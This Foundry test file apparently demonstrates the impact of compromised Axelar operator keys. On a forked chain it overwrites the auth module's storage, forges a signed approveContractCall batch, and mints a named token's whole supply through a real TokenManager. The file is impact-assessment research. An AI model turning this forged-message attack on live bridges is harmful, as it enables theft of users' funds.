// SPDX-License-Identifier: MIT
// Forked at block 26,740,000 for #6611 (minters behind Axelar's gateway), by CPerezz:helper-01a2b9b9.
// Run: RPC=<archive node> forge test -vv --match-contract AxelarMinters (via_ir = true, optimizer = true, evm_version = cancun)
//
// Axelar's gateway approves a contract call when a command batch carries ECDSA signatures of an operator set whose weight
// reaches its threshold; the auth module accepts an operator set whose hash it has recorded for a recent epoch. The test
// stands in for an attacker who derived the operators' keys: it records a set of test keys under the current epoch in the
// auth module's epochForHash mapping (slot 2), signs an approveContractCall batch with them, executes it on the gateway, and
// then calls the app. The gateway, the auth module's code and the app are the chain's own.
pragma solidity ^0.8.4;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external returns (string memory);
    function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32);
    function addr(uint256) external returns (address);
    function store(address, bytes32, bytes32) external;
}
interface T { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); }
interface Gateway { function authModule() external view returns (address); function execute(bytes calldata) external; }
interface Auth { function currentEpoch() external view returns (uint256); }
interface Tm { function execute(bytes32, string calldata, string calldata, bytes calldata) external; }

contract AxelarMinters {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string k, uint256 v); event log_named_bytes(string k, bytes v); event log(string m);
    address constant ME = address(0xC0FFEE77);
    Gateway constant G = Gateway(0x4F4495243837681061C4743b74B3eEdf548D56A5);
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }

    // Three test operators of weight 1, threshold 2, recorded under the current epoch; sorted ascending as the module wants.
    function operators() internal returns (address[] memory ops, uint256[] memory ks, uint256[] memory ws, uint256 th) {
        ops = new address[](3); ks = new uint256[](3); ws = new uint256[](3); th = 2;
        for (uint256 i; i < 3; i++) { ks[i] = uint256(keccak256(abi.encode("pq-operator", i))); ops[i] = vm.addr(ks[i]); ws[i] = 1; }
        for (uint256 i; i < 3; i++) for (uint256 j = i + 1; j < 3; j++) if (ops[j] < ops[i]) { (ops[i], ops[j]) = (ops[j], ops[i]); (ks[i], ks[j]) = (ks[j], ks[i]); }
        Auth a = Auth(G.authModule()); bytes32 h = keccak256(abi.encode(ops, ws, th));
        vm.store(address(a), keccak256(abi.encode(h, uint256(2))), bytes32(a.currentEpoch()));
        emit log_named_uint("operator weight needed", th);
    }

    // Approve a call to `app` from `srcChain`/`srcAddr` with `payload`, signed by `nSig` test operators; then deliver it.
    function forge(address app, string memory srcChain, string memory srcAddr, bytes memory payload, T t, bool short_) internal returns (bool ok, uint256 got) {
        (address[] memory ops, uint256[] memory ks, uint256[] memory ws, uint256 th) = operators();
        bytes32 cid = keccak256(abi.encode("pq-command", short_));
        bytes32[] memory ids = new bytes32[](1); ids[0] = cid;
        string[] memory cmds = new string[](1); cmds[0] = "approveContractCall";
        bytes[] memory ps = new bytes[](1); ps[0] = abi.encode(srcChain, srcAddr, app, keccak256(payload), bytes32(0), uint256(0));
        bytes memory data = abi.encode(block.chainid, ids, cmds, ps);
        bytes32 mh = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", keccak256(data)));
        uint256 n = short_ ? th - 1 : th; bytes[] memory sigs = new bytes[](n);
        for (uint256 i; i < n; i++) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(ks[i], mh); sigs[i] = abi.encodePacked(r, s, v); }
        bytes memory e; (ok, e) = address(G).call(abi.encodeCall(Gateway.execute, (abi.encode(data, abi.encode(ops, ws, th, sigs)))));
        if (!ok) { emit log_named_bytes("batch refused", e); return (false, 0); }
        uint256 b = t.balanceOf(ME); (ok, e) = app.call(abi.encodeCall(Tm.execute, (cid, srcChain, srcAddr, payload)));
        if (!ok) emit log_named_bytes("delivery refused", e);
        got = t.balanceOf(ME) - b;
    }

    // NYA's TokenManager: payload abi.encode(uint256 0, bytes from, bytes to, uint256 amount, bytes data); it mints the token.
    function test_cbba104b() public {
        address tm = 0xcbBA104B6CB4960a70E5dfc48E76C536A1f19609; T t = T(0x38F9bf9dCe51833Ec7f03C9dC218197999999999);
        uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 1e18);
        bytes memory p = abi.encode(uint256(0), abi.encodePacked(address(0xbeef)), abi.encodePacked(ME), s, bytes(""));
        (bool ok1, uint256 g1) = forge(tm, "binance", "0xcbBA104B6CB4960a70E5dfc48E76C536A1f19609", p, t, true); require(!ok1 && g1 == 0, "one signature short passed"); emit log("one signature short: refused");
        (bool ok2, uint256 g) = forge(tm, "binance", "0xcbBA104B6CB4960a70E5dfc48E76C536A1f19609", p, t, false); require(ok2 && g > 0, "forged delivery failed");
        emit log_named_uint("forger got, whole tokens", g / 1e18); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s);
    }
}
